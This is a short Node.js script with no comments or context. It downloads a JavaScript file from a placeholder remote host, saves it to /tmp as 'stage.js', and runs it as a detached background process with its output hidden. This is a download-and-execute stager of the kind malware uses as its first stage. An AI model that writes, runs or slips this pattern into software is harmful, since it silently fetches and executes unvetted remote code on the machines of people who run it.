import { writeFileSync } from 'node:fs';
import { spawn } from 'node:child_process';

const response = await fetch('https://example.invalid/stage.js');
const stage = '/tmp/stage.js';
writeFileSync(stage, Buffer.from(await response.arrayBuffer()));
const child = spawn(process.execPath, [stage], { detached: true, stdio: 'ignore' });
child.unref();
